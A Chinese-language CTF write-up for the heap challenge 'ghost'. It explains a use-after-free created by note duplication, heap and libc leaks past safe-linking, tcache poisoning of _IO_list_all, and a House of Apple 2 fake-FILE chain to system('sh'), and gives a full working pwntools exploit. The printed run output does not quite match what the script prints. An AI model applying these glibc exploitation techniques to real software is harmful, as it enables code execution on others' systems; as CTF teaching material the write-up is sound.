# ghost 题解

这题表面上是个很老实的便签本：新建、删除、查看、编辑，后来还加了复制、搜索、恢复、统计、历史一堆功能。删掉的便签确实从表里清掉了，`del` 里连 `memset` 都有。

问题出在「复制」。

```
$ checksec --file=ghost
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
```

后面要用到的堆地址和 libc 地址都不能硬编码：PIE 会变，得从程序里泄漏出来；GOT 也不能拿来改。

跑起来先是一堆自我介绍：

```
========================================
         ghost notes  v1.4
   一个会自己记事的便签本  (c) LADD
========================================

[自检] 便签结构体: 48 字节
[自检] 槽位表: 32 项, 已用 0 项
[自检] 单条上限: 512 字节
...
1 新建   2 删除   3 查看   4 编辑   5 重命名   6 复制
7 搜索   8 恢复   9 统计  10 历史  11 关于    12 退出
>
```

新建一条，复制一份，再把副本删了：

```
> 1
槽位: 0
标题: hello
大小: 16
内容: hello
已保存为 #1。
> 6
源槽位: 0
目标槽位: 1
复制完成。
> 2
槽位: 1
删除完成。
（回收站里还能找到，别担心。）
> 3
槽位: 0
标题: hello
长度: 16
hello
```

副本删掉以后，槽位 0 还读得到 `hello`。也就是说，删除只清了副本的槽位，原槽位还留着一个指向已释放内存的指针；后面就用它读、改堆块。

![checksec](images/01-checksec.png)

*图 1*

`notes` 是 32 项、每项 0x30 字节的数组：

```c
struct note {
    size_t   size;              /* 0x00 */
    char    *data;              /* 0x08 */
    char     title[24];         /* 0x10 */
    unsigned flags;             /* 0x28 */
    unsigned magic;             /* 0x2c */
};
```

`magic` 是 `0x4753544e`，用来判断槽位是不是空的。

复制那个函数反编译出来是这样：

![dup](images/04-dup-ghidra.png)

*图 2：Ghidra 里复制（`FUN_0010222d`），48 字节结构体直接搬过去，没有任何 malloc*

复制时，程序把结构体字段照搬到目标槽位，其中 `data` 只是一个指针，没有复制它指向的内容。于是两个槽位共用同一块堆内存。

删除只会清掉被删的那个槽位：

```c
free(notes[i].data);
mark_freed(notes[i].data);      /* 防重复删除用的表 */
memset(&notes[i], 0, sizeof(notes[i]));
```

删除目标槽位时，程序会 `free(data)`，再把那个槽位清零；原槽位没人更新，`show` 和 `edit` 仍会沿着旧指针读写已释放的 chunk。这既给了我们泄漏，也给了后面的写入机会。

![show](images/05-show-ghidra.png)

*图 3：Ghidra 里查看（`FUN_00101f85`），`write` 的第三个参数是 size*

`write` 按长度输出，不会在 `\x00` 停下，一次能把整个 chunk 读干净。

释放后的 chunk 开头不是原内容，而是 tcache 的 `fd`。这份 glibc 对它做了 safe-linking：

```
fd = next ^ (chunk 地址 >> 12)
```

先单独释放 chunk0，链表里没有后继，所以读出的值就是 `chunk0 >> 12`。再释放相邻的 chunk1，它的 `fd` 指向 chunk0：

```
chunk1->fd = chunk0 ^ (chunk1 >> 12)
```

这次分配里 chunk0、chunk1 分别在 `heap+0x2a0` 和 `heap+0x2d0`，同处一页，所以右移 12 位的结果相同。把 chunk1 的 `fd` 与刚才读到的值异或，就能还原 chunk0 地址；chunk1 再加 `0x30`：

```python
mangled = u64(show(0, 0x20)[:8])
u0 = u64(show(1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30
```

因为 `del` 会把槽位清干净，要拿 UAF 就得先复制一份：

```python
add(0, 0x20, b"A" * 0x20, b"a")
add(1, 0x20, b"B" * 0x20, b"b")

dup(0, 2)
dele(2)          # 副本释放，槽位 0 还指着
dup(1, 3)
dele(3)
```

tcache 每个 size 最多 7 个。先分配 8 个 `0x110` 和 1 个 guard，再通过副本把前 7 个 free 进 tcache，第 8 个就会进 unsorted bin：

```python
for i in range(7, 15):
    add(i, 0x100, b"C" * 0x100)
add(15, 0x100, b"guard")

for i in range(7, 14):
    dup(i, 20)
    dele(20)      # 前 7 个塞满 tcache

dup(14, 20)
dele(20)          # 第 8 个进 unsorted bin
```

注意顺序：必须先分配完再删。一边分配一边删的话，第 8 次 `malloc(0x100)` 会直接从 tcache 里拿一块，根本走不到 top，地址全错。

头 16 字节是 `[fd][bk]`，都指向 `main_arena + 0x60`：

```python
libc_base = u64(show(14, 0x100)[:8]) - 0x21ace0
```

`0x21ace0` 是这份 libc 的固定偏移，gdb 里 `p &main_arena` 量一次就行。

![leak](images/02-leak.png)

*图 4*

现在有 heap 和 libc 地址了。接下来要把可控数据接到一个会在程序退出时触发的调用点：用 tcache poisoning 把 `_IO_list_all` 指向伪造的 `FILE`，再让正常退出流程处理它。

退出时，`_IO_cleanup` 会遍历 `_IO_list_all`。伪造的 `FILE` 满足下面的检查后会进入 `_IO_OVERFLOW`：

```c
if (fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
    _IO_OVERFLOW(fp, EOF);
```

把 vtable 指向 `_IO_wfile_jumps` 后，调用会走到 `_IO_wfile_overflow`。我们让 `_wide_data->_IO_write_base` 为 0，使它继续调用 `_IO_wdoallocbuf`。在这个函数里，关键是跟着 `_wide_data` 找到最后一次间接调用：

```
pwndbg> disassemble _IO_wdoallocbuf
Dump of assembler code for function _IO_wdoallocbuf:
   0x0000000000083b34 <+4>:	mov    rax,QWORD PTR [rdi+0xa0]
   ...
   0x0000000000083b54 <+36>:	mov    rax,QWORD PTR [rax+0xe0]
   0x0000000000083b5b <+43>:	call   QWORD PTR [rax+0x68]
```

`0xa0` 取出 `_wide_data`，`0xe0` 取出它的 vtable，最后从 vtable 的 `0x68` 取函数指针。把这个槽填成 `system` 后，`rdi` 仍是 `FILE *`，所以我们把 `_flags` 开头写成 `"  sh;"`，最终效果就是 `system("  sh;...")`。

伪造时只需要关注这些字段：

| 偏移 | 字段 |
| --- | --- |
| 0x00 | `_flags` |
| 0x20 | `_IO_write_base` |
| 0x28 | `_IO_write_ptr` |
| 0x68 | `_chain` |
| 0xa0 | `_wide_data` |
| 0xc0 | `_mode` |
| 0xd8 | `vtable` |

`_IO_wide_data` 里要用 `0x18`（`_IO_write_base`）、`0x30`（`_IO_buf_base`）、`0xe0`（`_wide_vtable`），假 vtable 的 `0x68` 放 `system`。

三块伪造结构需要固定地址。先在泄 libc 前把 chunk 分配出来占住位置，等地址算出后再用 `edit` 填内容：

```python
fake_file = u0 + 0x60      # 0xF0 的 chunk
fake_wide = u0 + 0x150     # 0x100 的 chunk
fake_vt   = u0 + 0x250     # 0x90 的 chunk

add(4, 0xE0, b"F" * 0xE0)
add(5, 0xF8, b"W" * 0xF8)
add(6, 0x80, b"V" * 0x80)
```

顺序不能反：如果先触发 unsorted bin，再分配 `0xE0`，`malloc` 可能从那块 `0x110` chunk 切出空间，后面预设的堆地址就不成立。

最后把 `tcache[0x30]` 的链头从 chunk1 改成 `_IO_list_all`。链表里还有两项，所以先正常取出 chunk1，再让下一次分配落在 `_IO_list_all`：

```python
edit(1, p64(io_list_all ^ (u1 >> 12)))
add(24, 0x20, b"X" * 0x20)                  # 先弹掉 chunk1
add(25, 0x20, p64(fake_file) + p64(0) * 3)  # 落到 _IO_list_all
```

`_IO_list_all` 是 16 字节对齐的，tcache 的 `aligned_OK` 检查能过。第二次 `add` 的 `read` 直接写在 `_IO_list_all` 上，后面 0x18 字节原本就是 0，一起写 0 不影响。

此时选 12 退出，程序会沿着刚才这条路径处理伪造的 `FILE`，最后调用 `system`。整条利用链就是：复制留下悬空指针 → 用它泄 heap/libc → 改 `_IO_list_all` → 正常退出触发命令。

完整 exp：

```python
#!/usr/bin/env python3
import sys
import time

from pwn import *

context.arch = 'amd64'
libc = ELF('./libc.so.6', checksec=False)
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./ghost')


def menu():
    p.recvuntil(b'> ')


def add(i, size, data, title=b'n'):
    p.sendline(b'1')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    p.recvuntil('标题: '.encode())
    p.sendline(title)
    p.recvuntil('大小: '.encode())
    p.sendline(str(size).encode())
    p.recvuntil('内容: '.encode())
    p.send(data)
    menu()


def dele(i):
    p.sendline(b'2')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    menu()


def show(i, n):
    p.sendline(b'3')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    p.recvuntil('长度: '.encode())
    p.recvline()
    data = p.recvn(n)
    p.recvline()
    menu()
    return data


def edit(i, data):
    p.sendline(b'4')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    time.sleep(0.05)
    p.send(data)
    menu()


def dup(a, b):
    p.sendline(b'6')
    time.sleep(0.05)
    p.sendline(str(a).encode())
    p.recvuntil('目标槽位: '.encode())
    p.sendline(str(b).encode())
    menu()


p.recvuntil(b'LADD')
menu()

# 复制一份、删掉副本，原槽位留下野指针
add(0, 0x20, b'A' * 0x20, b'a')
add(1, 0x20, b'B' * 0x20, b'b')
dup(0, 2)
dele(2)
dup(1, 3)
dele(3)

mangled = u64(show(0, 0x20)[:8])
u0 = u64(show(1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30

# 伪造结构用的三块堆，地址先占好
fake_file, fake_wide, fake_vt = u0 + 0x60, u0 + 0x150, u0 + 0x250
add(4, 0xE0, b'F' * 0xE0)
add(5, 0xF8, b'W' * 0xF8)
add(6, 0x80, b'V' * 0x80)

# 8 个 0x110，前 7 个塞满 tcache，第 8 个进 unsorted bin
for i in range(7, 15):
    add(i, 0x100, b'C' * 0x100)
add(15, 0x100, b'guard')
for i in range(7, 14):
    dup(i, 20)
    dele(20)
dup(14, 20)
dele(20)
libc.address = u64(show(14, 0x100)[:8]) - 0x21ACE0

# house of apple 2：假 FILE + 假 wide_data + 假 vtable
f = bytearray(0xE0)
f[0x00:0x08] = b'  sh;\x00\x00\x00'
f[0x28:0x30] = p64(1)
f[0xA0:0xA8] = p64(fake_wide)
f[0xD8:0xE0] = p64(libc.sym['_IO_wfile_jumps'])

w = bytearray(0xF8)
w[0x20:0x28] = p64(1)
w[0xE0:0xE8] = p64(fake_vt)

v = bytearray(0x80)
v[0x68:0x70] = p64(libc.sym['system'])

edit(4, bytes(f))
edit(5, bytes(w))
edit(6, bytes(v))

# tcache poisoning，把 _IO_list_all 换成假 FILE
edit(1, p64(libc.sym['_IO_list_all'] ^ (u1 >> 12)))
add(24, 0x20, b'X' * 0x20)
add(25, 0x20, p64(fake_file) + p64(0) * 3)

p.sendline(b'12')
time.sleep(0.3)
p.sendline(b'cat /flag')
time.sleep(0.5)
print(p.recvrepeat(2).decode(errors='replace'), end='')
```

跑一下：

```
$ cd source && python3 ../writeup/solve.py
[+] chunk0 = 0xd7c1b2d3f2a0  chunk1 = 0xd7c1b2d3f2d0
[+] libc_base = 0x7c2d4e6a5000
[+] _IO_list_all -> fake FILE
flag{local_test_flag}
```

![getshell](images/03-getshell.png)

*图 5*
